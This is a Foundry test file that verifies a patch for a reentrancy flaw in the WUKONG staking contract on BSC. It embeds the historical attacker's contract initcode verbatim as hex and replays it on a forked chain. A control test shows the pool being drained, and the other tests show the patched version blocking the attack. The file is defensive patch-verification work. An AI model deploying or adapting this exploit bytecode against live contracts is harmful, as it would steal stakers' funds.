// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {WUKONGReentrancyExploit} from "./2026-03-WUKONGStaking.sol";

// Patch verification for the WUKONG Staking reentrancy (BSC, Mar 2026).
//
// The fix (patch/fix.diff) is the unstake() change WUKONG shipped in StakingUpgradeableV11
// (0xf50e1682e4ec39d2b0a15a5e3fab8ceddf47577d): the position is closed (isStaking = false,
// amount/lpAmount/startTime = 0) BEFORE the payout, and the payout is
// payable(msg.sender).transfer(bnbReceived) (2300-gas stipend) instead of a full-gas call.
// The patched runtime in patch/runtime/<impl>.hex is the patched V10 source compiled with the
// on-chain implementation's exact settings (solc 0.8.30, via-IR, prague), immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode. It is etched over the implementation behind the proxy.
//
// Attacks:
//  - the PoC test's attack (test/WUKONGStaking_exp.sol): the historical CREATE initcode replayed
//    from the attacker EOA with the real tx gas limit (control + patched);
//  - the Playground's synthetic exploit (test/2026-03-WUKONGStaking.sol), patched run only: its
//    vulnerable run re-enters 90 levels deep and needs a 3e9 gas ceiling (the bundle's attack gas
//    limit), above forge's default 2^30.
//
// Run offline: _shared/run_poc.sh 2026-03-WUKONGStaking_exp --match-path test/WUKONGStaking_patch.sol -vv

interface IStakingV10 {
    function stake() external payable;
    function unstake() external;
    function hasStaked(address user) external view returns (bool);
    function userStakeIndex(address user) external view returns (uint256);
    function stakeInfoList(uint256 index)
        external
        view
        returns (address user, uint256 amount, uint256 lpAmount, uint256 startTime, bool isStaking, bool isImported);
    function totalStakeLpAmount() external view returns (uint256);
    function totalStakeAmount() external view returns (uint256);
    function lpToken() external view returns (address);
    function isOpen() external view returns (bool);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
}

/// Same deployer as test/WUKONGStaking_exp.sol: CREATEs the historical initcode under a gas cap,
/// then forwards the selfdestructed BNB to the attacker in a separate full-gas call.
contract PatchReplayDeployer {
    function run(bytes memory code) external returns (address deployed) {
        assembly {
            deployed := create(0, add(code, 0x20), mload(code))
        }
    }

    function sweep(address to) external {
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok, "forward failed");
    }

    receive() external payable {}
}

contract WUKONGStakingPatchTest is Test {
    address constant ATTACKER = 0x13Be1Ae7C8413cC95f3566e9393c618D29965Ac8;
    IStakingV10 constant STAKING = IStakingV10(0x07D398c888c353565CF549bBeE3446791a49F285); // proxy
    address constant IMPL = 0xD828E972B7fC9aD4E6c29628A760386A94cFDeDA; // StakingUpgradeableV10
    uint256 constant FORK_BLOCK = 86_047_026; // same block as test/WUKONGStaking_exp.sol
    uint256 constant REAL_TX_GAS = 23_898_015; // same cap as test/WUKONGStaking_exp.sol
    string constant PATCHED_RUNTIME = "patch/runtime/0xd828e972b7fc9ad4e6c29628a760386a94cfdeda.hex";

    // Historical attack initcode, copied verbatim from test/WUKONGStaking_exp.sol.
    bytes constant ATTACK_INITCODE =
        hex"60806040525f604051610011906101a9565b604051809103905ff08015801561"
        hex"002a573d5f803e3d5ffd5b5090508073ffffffffffffffffffffffffffffffff"
        hex"ffffffff1663c04062266040518163ffffffff1660e01b81526004015f604051"
        hex"808303815f87803b158015610072575f80fd5b505af1158015610084573d5f80"
        hex"3e3d5ffd5b505050505f604051610095906101a9565b604051809103905ff080"
        hex"1580156100ae573d5f803e3d5ffd5b5090508073ffffffffffffffffffffffff"
        hex"ffffffffffffffff1663c04062266040518163ffffffff1660e01b8152600401"
        hex"5f604051808303815f87803b1580156100f6575f80fd5b505af1158015610108"
        hex"573d5f803e3d5ffd5b505050505f604051610119906101a9565b604051809103"
        hex"905ff080158015610132573d5f803e3d5ffd5b5090508073ffffffffffffffff"
        hex"ffffffffffffffffffffffff1663c04062266040518163ffffffff1660e01b81"
        hex"526004015f604051808303815f87803b15801561017a575f80fd5b505af11580"
        hex"1561018c573d5f803e3d5ffd5b505050503373ffffffffffffffffffffffffff"
        hex"ffffffffffffff16ff5b610bd8806101b78339019056fe60a060405234801561"
        hex"000f575f80fd5b503373ffffffffffffffffffffffffffffffffffffffff1660"
        hex"808173ffffffffffffffffffffffffffffffffffffffff168152505060805161"
        hex"0b756100635f395f81816104e001526105190152610b755ff3fe608060405260"
        hex"04361061002c575f3560e01c8063848008121461016c578063c0406226146101"
        hex"9457610168565b366101685760015f9054906101000a900460ff16801561004d"
        hex"575060965f54105b15610166577307d398c888c353565cf549bbee3446791a49"
        hex"f28573ffffffffffffffffffffffffffffffffffffffff1663c93c8f34306040"
        hex"518263ffffffff1660e01b815260040161009f91906106c5565b602060405180"
        hex"830381865afa1580156100ba573d5f803e3d5ffd5b505050506040513d601f19"
        hex"601f820116820180604052508101906100de919061071b565b15610165575f80"
        hex"8154809291906100f49061077c565b91905055507307d398c888c353565cf549"
        hex"bbee3446791a49f28573ffffffffffffffffffffffffffffffffffffffff1663"
        hex"2def66206040518163ffffffff1660e01b81526004015f604051808303815f87"
        hex"803b158015610152575f80fd5b505af1925050508015610163575060015b505b"
        hex"5b005b5f80fd5b348015610177575f80fd5b5061019260048036038101906101"
        hex"8d9190610878565b6101aa565b005b34801561019f575f80fd5b506101a86105"
        hex"17565b005b7358f876857a02d6762e0101bb5c46a8c1ed44dc1673ffffffffff"
        hex"ffffffffffffffffffffffffffffff163373ffffffffffffffffffffffffffff"
        hex"ffffffffffff16146101f5575f80fd5b73bb4cdb9cbd36b01bd1cbaebf2de08d"
        hex"9173bc095c73ffffffffffffffffffffffffffffffffffffffff16632e1a7d4d"
        hex"671be4f459be8900006040518263ffffffff1660e01b815260040161024a9190"
        hex"61090b565b5f604051808303815f87803b158015610261575f80fd5b505af115"
        hex"8015610273573d5f803e3d5ffd5b505050507307d398c888c353565cf549bbee"
        hex"3446791a49f28573ffffffffffffffffffffffffffffffffffffffff16633a4b"
        hex"66f1671bc16d674ec800006040518263ffffffff1660e01b81526004015f6040"
        hex"51808303818588803b1580156102d9575f80fd5b505af11580156102eb573d5f"
        hex"803e3d5ffd5b50505050506001805f6101000a81548160ff0219169083151502"
        hex"179055505f80819055507307d398c888c353565cf549bbee3446791a49f28573"
        hex"ffffffffffffffffffffffffffffffffffffffff16632def66206040518163ff"
        hex"ffffff1660e01b81526004015f604051808303815f87803b158015610368575f"
        hex"80fd5b505af115801561037a573d5f803e3d5ffd5b505050505f60015f610100"
        hex"0a81548160ff0219169083151502179055505f60016126f7612710671be4f459"
        hex"be8900006103b39190610924565b6103bd9190610992565b6103c791906109c2"
        hex"565b905073bb4cdb9cbd36b01bd1cbaebf2de08d9173bc095c73ffffffffffff"
        hex"ffffffffffffffffffffffffffff1663d0e30db0826040518263ffffffff1660"
        hex"e01b81526004015f604051808303818588803b158015610423575f80fd5b505a"
        hex"f1158015610435573d5f803e3d5ffd5b505050505073bb4cdb9cbd36b01bd1cb"
        hex"aebf2de08d9173bc095c73ffffffffffffffffffffffffffffffffffffffff16"
        hex"63a9059cbb7358f876857a02d6762e0101bb5c46a8c1ed44dc16836040518363"
        hex"ffffffff1660e01b815260040161049d9291906109f5565b6020604051808303"
        hex"815f875af11580156104b9573d5f803e3d5ffd5b505050506040513d601f1960"
        hex"1f820116820180604052508101906104dd919061071b565b507f000000000000"
        hex"000000000000000000000000000000000000000000000000000073ffffffffff"
        hex"ffffffffffffffffffffffffffffff16ff5b7f00000000000000000000000000"
        hex"0000000000000000000000000000000000000073ffffffffffffffffffffffff"
        hex"ffffffffffffffff163373ffffffffffffffffffffffffffffffffffffffff16"
        hex"1461056e575f80fd5b671bc16d674ec800007307d398c888c353565cf549bbee"
        hex"3446791a49f28573ffffffffffffffffffffffffffffffffffffffff16639440"
        hex"9a566040518163ffffffff1660e01b8152600401602060405180830381865afa"
        hex"1580156105d4573d5f803e3d5ffd5b505050506040513d601f19601f82011682"
        hex"0180604052508101906105f89190610a30565b10610684577358f876857a02d6"
        hex"762e0101bb5c46a8c1ed44dc1673ffffffffffffffffffffffffffffffffffff"
        hex"ffff1663022c0d9f671be4f459be8900005f306040518463ffffffff1660e01b"
        hex"815260040161065693929190610af7565b5f604051808303815f87803b158015"
        hex"61066d575f80fd5b505af115801561067f573d5f803e3d5ffd5b505050505b56"
        hex"5b5f73ffffffffffffffffffffffffffffffffffffffff82169050919050565b"
        hex"5f6106af82610686565b9050919050565b6106bf816106a5565b82525050565b"
        hex"5f6020820190506106d85f8301846106b6565b92915050565b5f80fd5b5f80fd"
        hex"5b5f8115159050919050565b6106fa816106e6565b8114610704575f80fd5b50"
        hex"565b5f81519050610715816106f1565b92915050565b5f602082840312156107"
        hex"305761072f6106de565b5b5f61073d84828501610707565b9150509291505056"
        hex"5b7f4e487b710000000000000000000000000000000000000000000000000000"
        hex"00005f52601160045260245ffd5b5f819050919050565b5f6107868261077356"
        hex"5b91507fffffffffffffffffffffffffffffffffffffffffffffffffffffffff"
        hex"ffffffff82036107b8576107b7610746565b5b600182019050919050565b6107"
        hex"cc816106a5565b81146107d6575f80fd5b50565b5f813590506107e7816107c3"
        hex"565b92915050565b6107f681610773565b8114610800575f80fd5b50565b5f81"
        hex"359050610811816107ed565b92915050565b5f80fd5b5f80fd5b5f80fd5b5f80"
        hex"83601f84011261083857610837610817565b5b8235905067ffffffffffffffff"
        hex"8111156108555761085461081b565b5b60208301915083600182028301111561"
        hex"08715761087061081f565b5b9250929050565b5f805f805f6080868803121561"
        hex"0891576108906106de565b5b5f61089e888289016107d9565b95505060206108"
        hex"af88828901610803565b94505060406108c088828901610803565b9350506060"
        hex"86013567ffffffffffffffff8111156108e1576108e06106e2565b5b6108ed88"
        hex"828901610823565b92509250509295509295909350565b61090581610773565b"
        hex"82525050565b5f60208201905061091e5f8301846108fc565b92915050565b5f"
        hex"61092e82610773565b915061093983610773565b925082820261094781610773"
        hex"565b9150828204841483151761095e5761095d610746565b5b5092915050565b"
        hex"7f4e487b71000000000000000000000000000000000000000000000000000000"
        hex"005f52601260045260245ffd5b5f61099c82610773565b91506109a783610773"
        hex"565b9250826109b7576109b6610965565b5b828204905092915050565b5f6109"
        hex"cc82610773565b91506109d783610773565b92508282019050808211156109ef"
        hex"576109ee610746565b5b92915050565b5f604082019050610a085f8301856106"
        hex"b6565b610a1560208301846108fc565b9392505050565b5f81519050610a2a81"
        hex"6107ed565b92915050565b5f60208284031215610a4557610a446106de565b5b"
        hex"5f610a5284828501610a1c565b91505092915050565b5f819050919050565b5f"
        hex"819050919050565b5f610a87610a82610a7d84610a5b565b610a64565b610773"
        hex"565b9050919050565b610a9781610a6d565b82525050565b5f82825260208201"
        hex"905092915050565b7f0100000000000000000000000000000000000000000000"
        hex"0000000000000000005f82015250565b5f610ae1600183610a9d565b9150610a"
        hex"ec82610aad565b602082019050919050565b5f608082019050610b0a5f830186"
        hex"6108fc565b610b176020830185610a8e565b610b2460408301846106b6565b81"
        hex"81036060830152610b3581610ad5565b905094935050505056fea26469706673"
        hex"58221220e3c61538f135af0ab99c8c998cb190bfed90bb6e4edc1bded5aeaa50"
        hex"af900c9364736f6c63430008140033";

    IERC20Min lp;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        lp = IERC20Min(STAKING.lpToken());
        vm.label(address(STAKING), "StakingProxy");
        vm.label(IMPL, "StakingUpgradeableV10");
        vm.label(address(lp), "WBNB/WUKONG LP");
    }

    function _applyPatch() internal {
        vm.etch(IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The PoC test's attack: replay the historical CREATE from the attacker EOA.
    function _replayHistoricalAttack() internal returns (address deployed) {
        PatchReplayDeployer dep = new PatchReplayDeployer();
        bytes memory code = ATTACK_INITCODE;
        vm.prank(ATTACKER, ATTACKER);
        deployed = dep.run{gas: REAL_TX_GAS}(code);
        dep.sweep(ATTACKER);
    }

    /// Control: on the original implementation the re-entrant unstake() drains pooled LP.
    function test_vulnerable_reentrancyDrainsPooledLp() public {
        vm.deal(ATTACKER, 0);
        uint256 lpBefore = lp.balanceOf(address(STAKING));
        address deployed = _replayHistoricalAttack();
        uint256 lpAfter = lp.balanceOf(address(STAKING));

        emit log_named_decimal_uint("vulnerable: attacker BNB profit", ATTACKER.balance, 18);
        emit log_named_decimal_uint("vulnerable: staking LP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: staking LP after", lpAfter, 18);
        emit log_named_decimal_uint("vulnerable: LP drained", lpBefore - lpAfter, 18);
        assertTrue(deployed != address(0), "historical attack succeeds");
        assertGt(ATTACKER.balance, 50 ether, "vulnerable staking should be drained");
        assertGt(lpBefore - lpAfter, 50_000 ether, "other stakers' LP is removed");
    }

    /// The patched implementation: the same historical attack fails and the pooled LP stays put.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        vm.deal(ATTACKER, 0);
        uint256 lpBefore = lp.balanceOf(address(STAKING));
        uint256 totalLpBefore = STAKING.totalStakeLpAmount();
        uint256 totalAmountBefore = STAKING.totalStakeAmount();

        address deployed = _replayHistoricalAttack();

        emit log_named_address("patched: attack contract (0 = CREATE reverted)", deployed);
        emit log_named_decimal_uint("patched: attacker BNB profit", ATTACKER.balance, 18);
        emit log_named_decimal_uint("patched: staking LP before", lpBefore, 18);
        emit log_named_decimal_uint("patched: staking LP after", lp.balanceOf(address(STAKING)), 18);
        assertEq(deployed, address(0), "attack transaction reverts");
        assertEq(ATTACKER.balance, 0, "attacker gains nothing");
        assertEq(lp.balanceOf(address(STAKING)), lpBefore, "pooled LP untouched");
        assertEq(STAKING.totalStakeLpAmount(), totalLpBefore, "LP accounting untouched");
        assertEq(STAKING.totalStakeAmount(), totalAmountBefore, "stake accounting untouched");
    }

    /// The Playground's synthetic exploit against the patched implementation: it reverts.
    function test_patched_playgroundExploitBlocked() public {
        _applyPatch();
        vm.deal(ATTACKER, 0);
        uint256 lpBefore = lp.balanceOf(address(STAKING));
        WUKONGReentrancyExploit exploit = new WUKONGReentrancyExploit{salt: bytes32(uint256(0x5715))}(ATTACKER);

        vm.prank(ATTACKER, ATTACKER);
        vm.expectRevert(bytes(""));
        exploit.attack();

        emit log_named_decimal_uint("patched (Playground exploit): attacker BNB", ATTACKER.balance, 18);
        assertEq(ATTACKER.balance, 0, "attacker gains nothing");
        assertEq(lp.balanceOf(address(STAKING)), lpBefore, "pooled LP untouched");
        assertFalse(STAKING.hasStaked(address(exploit)), "no position left behind");
    }

    /// The patch keeps staking working: an honest staker unstakes exactly once, gets BNB,
    /// and only their own LP leaves the pool.
    function test_patched_honestStakeUnstakeWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);

        vm.prank(alice, alice);
        STAKING.stake{value: 1 ether}();
        assertTrue(STAKING.hasStaked(alice), "alice staked");
        (,, uint256 aliceLp,,,) = STAKING.stakeInfoList(STAKING.userStakeIndex(alice));
        assertGt(aliceLp, 0, "position has LP");

        uint256 lpBefore = lp.balanceOf(address(STAKING));
        uint256 totalLpBefore = STAKING.totalStakeLpAmount();
        uint256 aliceBnbBefore = alice.balance;

        vm.prank(alice, alice);
        STAKING.unstake();

        uint256 bnbBack = alice.balance - aliceBnbBefore;
        emit log_named_decimal_uint("patched: alice LP position", aliceLp, 18);
        emit log_named_decimal_uint("patched: alice BNB back", bnbBack, 18);
        assertGt(bnbBack, 0.3 ether, "alice receives the BNB half of her LP");
        assertEq(lpBefore - lp.balanceOf(address(STAKING)), aliceLp, "only alice's LP leaves the pool");
        assertEq(totalLpBefore - STAKING.totalStakeLpAmount(), aliceLp, "accounting reduced by alice's LP");
        assertFalse(STAKING.hasStaked(alice), "position closed");
        (, uint256 amt, uint256 lpLeft,, bool isStaking,) = STAKING.stakeInfoList(STAKING.userStakeIndex(alice));
        assertEq(amt, 0);
        assertEq(lpLeft, 0);
        assertFalse(isStaking);

        vm.prank(alice, alice);
        vm.expectRevert(bytes("No stake found"));
        STAKING.unstake();
    }
}
